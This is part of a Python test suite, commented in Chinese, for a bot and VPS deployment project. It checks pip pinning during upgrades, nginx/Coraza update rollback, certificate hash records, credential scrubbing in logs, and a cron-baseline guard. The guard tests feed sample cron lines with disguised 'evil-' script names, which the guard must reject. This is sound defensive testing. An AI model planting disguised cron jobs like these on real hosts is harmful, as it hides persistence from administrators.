        install = _read("install.sh")
        ops = _read("tgbot/client_ops.py")
        # deploy：cmd_install 与 cmd_upgrade 各一处 grep 检查。
        self.assertEqual(
            deploy.count('grep -q "^pip==$MBOT_PINNED_PIP'), 2, deploy)
        # install：setup_venv、auto-upgrade 子 shell、cmd_upgrade 各一处。
        self.assertEqual(
            install.count('grep -q "^pip==$MBOT_PINNED_PIP'), 3, install)
        # client_ops：Python 等价实现（re.search + PINNED_PIP）。
        self.assertIn('re.search(r"^pip==%s[ \\t]" % re.escape(PINNED_PIP)',
                      ops)

    def _run_upgrade(self, pip_line):
        from tgbot import client_ops
        with tempfile.TemporaryDirectory() as tmp:
            with open(os.path.join(tmp, "requirements-pip.lock"),
                      "w") as f:
                f.write(pip_line + "\n")
            with open(os.path.join(tmp, "requirements.lock"), "w") as f:
                f.write("requests==2.32.3 \\\n"
                        "    --hash=sha256:00000000000000000000000000000000"
                        "0000000000000000000000000000000000\n")

            def fake_run(cmd, timeout=None):
                if "rev-parse" in cmd:
                    return _completed(0, stdout=NEW_HEAD + "\n")
                return _completed(0)

            with patch.object(client_ops, "is_git_repo",
                              return_value=True), \
                    patch.object(client_ops, "_run",
                                 side_effect=fake_run), \
                    patch.object(client_ops, "_run_pip_install") as pip, \
                    patch.object(client_ops,
                                 "restart_service") as restart:
                try:
                    result = client_ops.upgrade_client(
                        path=tmp, pinned_tag=NEW_TAG,
                        pinned_commit=NEW_HEAD)
                    return result, pip, restart, None
                except RuntimeError as exc:
                    return None, pip, restart, exc

    def test_upgrade_client_refuses_mismatched_pip_lock(self):
        result, pip, restart, exc = self._run_upgrade(
            "pip==99.9  --hash=sha256:00000000000000000000000000000000"
            "0000000000000000000000000000000000000000")
        self.assertIsNone(result)
        self.assertIsNotNone(exc)
        self.assertIn("pip", str(exc))
        pip.assert_not_called()
        restart.assert_not_called()

    def test_upgrade_client_accepts_pinned_pip_lock(self):
        result, pip, restart, exc = self._run_upgrade(
            "pip==26.3  --hash=sha256:00000000000000000000000000000000"
            "0000000000000000000000000000000000000000")
        self.assertIsNone(exc, exc)
        self.assertEqual(result, "已升级到 %s" % NEW_TAG)
        self.assertEqual(pip.call_count, 2)
        self.assertEqual(restart.call_count, 2)


class TestL3Prompt(unittest.TestCase):
    """L-3：机器人手动升级提示词顺序——先钉 pip（requirements-pip.
    lock），再 fetch + 签出 tag，签出后 rev-parse HEAD 与 PINNED_COMMIT
    核对，然后装 requirements.lock，最后重启两个服务。"""

    def test_manual_upgrade_prompt_order(self):
        text = _read("tgbot/handlers_extra.py")
        start = text.index('if action == "upgrade":')
        window = text[start:start + 2500]
        steps = ("requirements-pip.lock", "git fetch origin --tags",
                 "git rev-parse HEAD", "PINNED_COMMIT",
                 "requirements.lock", "rbot-clone-web")
        idxs = [window.index(s) for s in steps]
        self.assertEqual(idxs, sorted(idxs),
                         "提示词步骤顺序不对：%r" % (idxs,))


class TestL4Health(unittest.TestCase):
    """L-4：install.sh cmd_upgrade 健康检查失败时不打印“升级完成”，
    改 warn + 返回 1。"""

    def test_health_failure_no_ok_and_returns_one(self):
        text = _read("install.sh")
        body = text.split("cmd_upgrade() {")[1].split("\n}\n")[0]
        self.assertNotIn("health_check || warn", body)
        i_check = body.index("if health_check; then")
        i_ok = body.index("升级完成", i_check)
        i_ret = body.index("return 1", i_check)
        self.assertLess(i_check, i_ok)
        self.assertLess(i_ok, i_ret)
        self.assertIn("MBOT_LAST_BACKUP", body[i_check:i_ret + 20])


class TestL5Nginx(unittest.TestCase):
    """L-5：nginx-auto-update.sh 四项小毛病——失败分支也剪备份、
    cp -a、apt-get update 失败记 ERROR、回滚后重启失败返回非零。"""

    def test_prune_backups_on_all_failure_exits(self):
        text = _read("scripts/nginx-auto-update.sh")
        block = text.split('if [ -n "$CANDIDATE_VER" ]')[1]
        for stage in ("安装新版", "配置校验 nginx -t", "重启",
                      "重启后健康检查", "Coraza 模块加载核查"):
            seg = block.split('rollback_nginx "%s"' % stage)[1]
            self.assertIn("prune_backups",
                          seg.split("exit 1")[0], stage)

    def test_backup_and_rollback_use_cp_a(self):
        text = _read("scripts/nginx-auto-update.sh")
        self.assertIn('cp -a /etc/nginx "$BACKUP_DIR"', text)
        self.assertIn('cp -a "$BACKUP_DIR" /etc/nginx', text)
        self.assertNotIn("cp -r ", text)

    def test_apt_update_failure_logs_error_and_exits(self):
        text = _read("scripts/nginx-auto-update.sh")
        i = text.index("apt-get -o DPkg::Lock::Timeout=120 update")
        window = text[i:i + 400]
        self.assertIn("ERROR: apt-get update 失败", window)
        self.assertIn("exit 1", window)

    def test_rollback_returns_nonzero_when_restart_fails(self):
        text = _read("scripts/nginx-auto-update.sh")
        fn = _extract_fn(text, "rollback_nginx")
        with tempfile.TemporaryDirectory() as tmp:
            backup = os.path.join(tmp, "nginx.bak.2026-11-30_000000")
            os.mkdir(backup)
            log = os.path.join(tmp, "test.log")
            harness = (
                f'LOG="{log}"\nBACKUP_DIR="{backup}"\n'
                'rm() { :; }\n'
                'cp() { :; }\n'
                'systemctl() { return 1; }\n'
                + fn + '\nrollback_nginx "重启"; echo "RC=$?"\n'
            )
            result = _run_bash(harness)
            self.assertIn("RC=1", result.stdout, result.stderr)


class TestLegoRecord(unittest.TestCase):
    """4a：lego 二进制哈希记录写入失败明确 warn，不再 || true 静默吞掉；
    失败不留不完整状态（tarball 已验、二进制可用），下次重验重装。"""

    def test_static_record_failure_warns_and_checks_nonempty(self):
        text = _read("install.sh")
        fn = _extract_fn(text, "install_lego")
        self.assertIn("_lego_record_ok", fn)
        self.assertIn('[ -s "$LEGO_SHA_FILE" ]', fn)
        self.assertIn("哈希记录写入失败", fn)
        # 记录写入那几步不再挂 || true 静默吞错。
        rec = fn[fn.index("local _lego_record_ok"):]
        self.assertNotIn("|| true", rec)

    def _lego_harness(self, tmp, lego_dir):
        fn = _extract_fn(_read("install.sh"), "install_lego")
        fixed = "a" * 64
        return (
            'L() { printf "%%s" "$1"; }\n'
            'info() { echo "INFO: $*"; }\n'
            'warn() { echo "WARN: $*"; }\n'
            'ok() { echo "OK: $*"; }\n'
            'curl() { local out="" prev=""; for a in "$@"; do '
            'if [ "$prev" = "-o" ]; then out="$a"; fi; prev="$a"; done; '
            ': > "$out"; }\n'
            'sha256sum() { echo "%s  $1"; }\n'
            'tar() { local dir="" prev=""; for a in "$@"; do '
            'if [ "$prev" = "-C" ]; then dir="$a"; fi; prev="$a"; done; '
            ': > "$dir/lego"; }\n'
            'LEGO_VERSION="v5.7.0"\n'
            'LEGO_SHA256_AMD64="%s"\n'
            'LEGO_SHA256_ARM64="%s"\n'
            'LEGO_BIN="%s"\n'
            'LEGO_DIR="%s"\n'
            'LEGO_SHA_FILE="$LEGO_DIR/.lego.sha256"\n'
            % (fixed, fixed, fixed, os.path.join(tmp, "lego-bin"),
               lego_dir)
            + fn + '\ninstall_lego; echo "RC=$?"\n'
        )

    def test_install_records_hash_and_chmods_600(self):
        with tempfile.TemporaryDirectory() as tmp:
            lego_dir = os.path.join(tmp, "lego")
            result = _run_bash(self._lego_harness(tmp, lego_dir))
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertIn("RC=0", result.stdout)
            record = os.path.join(lego_dir, ".lego.sha256")
            self.assertTrue(os.path.isfile(record))
            with open(record, encoding="utf-8") as f:
                self.assertEqual(f.read().strip(), "a" * 64)
            self.assertEqual(stat.S_IMODE(os.stat(record).st_mode), 0o600)
            self.assertNotIn("哈希记录写入失败", result.stdout)

    def test_record_failure_warns_but_install_still_usable(self):
        with tempfile.TemporaryDirectory() as tmp:
            # LEGO_DIR 藏在一个普通文件下面：mkdir/chmod/写记录全失败。
            blocker = os.path.join(tmp, "blocker")
            with open(blocker, "w") as f:
                f.write("x")
            lego_dir = os.path.join(blocker, "lego")
            result = _run_bash(self._lego_harness(tmp, lego_dir))
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertIn("RC=0", result.stdout)
            self.assertIn("哈希记录写入失败", result.stdout)


class TestLegoLogScrub(unittest.TestCase):
    """4b：lego 原始输出日志 $LEGO_DIR/lego-last.log 脱敏 + 0600；
    CF Token/Key 值只从 $LEGO_DIR/env 里读（不走 argv），写日志前后
    两条路径都 scrub。"""

    def test_static_scrub_on_both_paths_and_mode_600(self):
        text = _read("install.sh")
        fn = _extract_fn(text, "scrub_lego_log")
        self.assertIn("CF_DNS_API_TOKEN", fn)
        self.assertIn("CF_API_KEY", fn)
        self.assertIn('"[REDACTED]"', fn)
        self.assertIn('chmod 600 "$log"', fn)
        # 凭据值只从 env 文件读进 python，不经过命令行参数。
        self.assertIn('python3 - "$log" "$LEGO_DIR/env"', fn)
        body = text.split("request_domain_cert_cfdns() {")[1]
        body = body[:body.index("\n}\n")]
        self.assertEqual(body.count('scrub_lego_log "$lego_log"'), 2)

    def test_functional_scrub_redacts_runtime_credentials(self):
        with tempfile.TemporaryDirectory() as tmp:
            token = "tok-" + "B" * 24
            key = "K" * 37
            email = "test-user@example.com"
            with open(os.path.join(tmp, "env"), "w") as f:
                f.write("CF_DNS_API_TOKEN=%s\n" % token)
                f.write("CF_API_KEY=%s\n" % key)
                f.write("CF_API_EMAIL=%s\n" % email)
            log = os.path.join(tmp, "lego-last.log")
            with open(log, "w") as f:
                f.write("lego: trying token %s and key %s for %s\n"
                        % (token, key, email))
            fn = _extract_fn(_read("install.sh"), "scrub_lego_log")
            harness = ('LEGO_DIR="%s"\n' % tmp + fn
                       + '\nscrub_lego_log "%s"; echo "RC=$?"\n' % log
                       + '\nscrub_lego_log "%s"; echo "RC2=$?"\n'
                       % os.path.join(tmp, "no-such.log"))
            result = _run_bash(harness)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertIn("RC=0", result.stdout)
            self.assertIn("RC2=0", result.stdout)
            with open(log, encoding="utf-8") as f:
                cleaned = f.read()
            self.assertNotIn(token, cleaned)
            self.assertNotIn(key, cleaned)
            self.assertIn("[REDACTED]", cleaned)
            self.assertEqual(stat.S_IMODE(os.stat(log).st_mode), 0o600)


class TestBatch5GuardTemplate(unittest.TestCase):
    """批 5-1：守护基线模板精确绝对路径锚定——伪装名 cron 行拒绝，
    标准路径采纳；自动采纳前核验目标文件存在且是常规文件（非符号
    链接），不能证明可信时只报警、不更新基线。"""

    def _guard_fns(self, *names):
        text = _read("scripts/vps_security_guard.sh")
        return "".join(_extract_fn(text, n) for n in names)

    def _check(self, line):
        fns = self._guard_fns("is_known_good_line")
        harness = (fns + '\nLINE=%s\n' % _shq(line)
                   + 'if is_known_good_line "$LINE"; then echo GOOD; '
                     'else echo REJECT; fi\n')
        return _run_bash(harness)

    def test_disguised_script_name_rejected(self):
        for line in (
            "0 4 * * * /usr/local/bin/evil-vps_security_guard.sh",
            "0 4 * * * /usr/local/bin/x-vps_security_guard.sh",
            "0 4 * * * /usr/local/bin/sub/vps_security_guard.sh",
            "0 4 * * * /usr/local/bin/evil-oracle_traffic_guard.py",
        ):
            r = self._check(line)
            self.assertIn("REJECT", r.stdout, line)

    def test_standard_paths_accepted(self):
        for line in (
            "0 4 * * * /usr/local/bin/vps_security_guard.sh",
            "*/10 * * * * /usr/bin/python3 "
            "/usr/local/bin/oracle_traffic_guard.py check",
            "/usr/local/bin/vps_security_guard.sh",
            "/usr/bin/python3 /usr/local/bin/mail_forwarder.py",
        ):
            r = self._check(line)
            self.assertIn("GOOD", r.stdout, line)

    def test_verified_requires_real_regular_file(self):
        # /opt 在模板白名单目录里；测试用真实文件/符号链接/缺失三种状态。
        target = "/opt/vps_security_guard.sh"
        if not os.access("/opt", os.W_OK):
            self.skipTest("/opt 不可写，跳过文件存在性核查")
        line = "0 4 * * * /opt/vps_security_guard.sh"
        fns = self._guard_fns("is_known_good_line",
                              "is_known_good_line_verified")
        harness = (fns + '\nLINE=%s\n' % _shq(line)
                   + 'if is_known_good_line_verified "$LINE"; then '
                     'echo VERIFIED; else echo UNVERIFIED; fi\n')
        try:
            with open(target, "w") as f:
                f.write("#!/bin/sh\n")
            self.assertIn("VERIFIED", _run_bash(harness).stdout)
            os.remove(target)
            os.symlink(os.path.join(ROOT, "scripts",
                                    "vps_security_guard.sh"), target)
            self.assertIn("UNVERIFIED", _run_bash(harness).stdout)
            os.remove(target)
            self.assertIn("UNVERIFIED", _run_bash(harness).stdout)
        finally:
            if os.path.islink(target) or os.path.isfile(target):
                os.remove(target)

    def test_verified_rejects_non_whitelisted_dir(self):
        with tempfile.TemporaryDirectory() as tmp:
            target = os.path.join(tmp, "vps_security_guard.sh")
            with open(target, "w") as f:
                f.write("#!/bin/sh\n")
            line = "0 4 * * * %s" % target
            fns = self._guard_fns("is_known_good_line",
                                  "is_known_good_line_verified")
            harness = (fns + '\nLINE=%s\n' % _shq(line)
                       + 'if is_known_good_line_verified "$LINE"; then '
                         'echo VERIFIED; else echo UNVERIFIED; fi\n')
            self.assertIn("UNVERIFIED", _run_bash(harness).stdout)


def _shq(text):
    """单引号包起来的 shell 字面量（测试行里不含单引号时够用；
    含单引号的行用 '\'' 转义）。"""
    return "'" + text.replace("'", "'\\''") + "'"


class TestBatch5CorazaDoubleCheck(unittest.TestCase):
    """批 5-2：nginx-auto-update 查 libnginx-mod-http-coraza 与
    libcoraza1 两个包的候选；缺任一时区分“模块已装→跳过升级”与
    “模块未装→允许 nginx 单独升级”；升级后核查 Coraza 模块实际加载。"""

    def _decision_block(self):
        text = _read("scripts/nginx-auto-update.sh")
        start = text.index("  CORAZA_WAS_INSTALLED=0")
        end = text.index("  # shellcheck disable=SC2086")
        return text[start:end]

    def _run_decision(self, mod_cand, lib_cand, installed):
        block = self._decision_block()
        harness = (
            'LOG="/dev/stdout"\n'
            'apt-cache() {\n'
            '  case "$2" in\n'
            '    libnginx-mod-http-coraza) echo "  Candidate: %s" ;;\n'
            '    libcoraza1) echo "  Candidate: %s" ;;\n'
            '  esac\n'
            '}\n'
            'coraza_installed() { [ "%s" = "1" ]; }\n'
            'prune_backups() { echo PRUNED; }\n'
            'CORAZA_PKGS=""\n'
            'CORAZA_NOTE="未升级（本发行版无 Coraza 包）"\n'
            % (mod_cand, lib_cand, installed)
            + block
            + '\necho "PKGS=$CORAZA_PKGS NOTE=$CORAZA_NOTE"\n'
        )
        return _run_bash(harness)

    def test_static_both_packages_checked(self):
        text = _read("scripts/nginx-auto-update.sh")
        self.assertIn("apt-cache policy libnginx-mod-http-coraza", text)
        self.assertIn("apt-cache policy libcoraza1", text)
        self.assertIn("CORAZA_MISSING", text)
        self.assertIn("拒绝单独升级 nginx", text)
        self.assertIn("允许只升级 nginx", text)
        self.assertIn("nginx -T 2>/dev/null | grep -q "
                      "'load_module.*coraza'", text)
        self.assertIn('rollback_nginx "Coraza 模块加载核查"', text)

    def test_both_candidates_upgrade_together(self):
        r = self._run_decision("1.8.1-1", "1.8.1-1", "1")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("PKGS=libnginx-mod-http-coraza libcoraza1",
                      r.stdout)
        self.assertIn("NOTE=已同步升级", r.stdout)

    def test_missing_libcoraza1_with_module_installed_skips(self):
        r = self._run_decision("1.8.1-1", "(none)", "1")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("ERROR", r.stdout)
        self.assertIn("libcoraza1", r.stdout)
        self.assertIn("PRUNED", r.stdout)

    def test_missing_libcoraza1_without_module_allows_nginx_only(self):
        r = self._run_decision("1.8.1-1", "(none)", "0")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("WARNING", r.stdout)
        self.assertIn("允许只升级 nginx", r.stdout)
        self.assertIn("libcoraza1", r.stdout)
        self.assertIn("PKGS= NOTE=未升级（缺候选包：libcoraza1）",
                      r.stdout)

    def test_both_missing_with_module_installed_skips(self):
        r = self._run_decision("(none)", "(none)", "1")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("拒绝单独升级 nginx", r.stdout)

    def test_both_missing_without_module_allows_nginx_only(self):
        r = self._run_decision("(none)", "(none)", "0")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("WARNING", r.stdout)
        self.assertIn("允许只升级 nginx", r.stdout)

    def _load_check_block(self):
        text = _read("scripts/nginx-auto-update.sh")
        start = text.index("  # 批 5（v2.29.2）：升级后核查")
        # 块后第一行是成功 echo（带 upgraded 字样）；块内的 ERROR echo
        # 是 6 空格缩进、且不含 upgraded，不能直接按 `  echo "[$(date `
        # 找（会截在块中间）。
        end = text.index("  echo \"[$(date '+%F %T')] upgraded", start)
        return text[start:end]

    def _run_load_check(self, installed, pkgs, t_output):
        with tempfile.TemporaryDirectory() as tmp:
            t_file = os.path.join(tmp, "nginx-T.txt")
            with open(t_file, "w") as f:
                f.write(t_output)
            harness = (
                'LOG="/dev/null"\n'
                'nginx() { cat "%s"; }\n'
                'rollback_nginx() { echo "ROLLED-BACK: $1"; }\n'
                'prune_backups() { echo PRUNED; }\n'
                'CORAZA_WAS_INSTALLED="%s"\n'
                'CORAZA_PKGS="%s"\n'
                % (t_file, installed, pkgs)
                + self._load_check_block()
                + '\necho CHECK-OK\n'
            )
            return _run_bash(harness)

    def test_load_check_passes_when_module_present(self):
        r = self._run_load_check(
            "1", "", "load_module /usr/lib/nginx/modules/ngx_http_coraza_module.so;\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("CHECK-OK", r.stdout)
        self.assertNotIn("ROLLED-BACK", r.stdout)

    def test_load_check_rolls_back_when_module_missing(self):
        r = self._run_load_check("1", "", "worker_processes auto;\n")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("ROLLED-BACK: Coraza 模块加载核查", r.stdout)
        self.assertIn("PRUNED", r.stdout)

    def test_load_check_skipped_when_no_coraza(self):
        r = self._run_load_check("0", "", "worker_processes auto;\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("CHECK-OK", r.stdout)


if __name__ == "__main__":
    unittest.main()
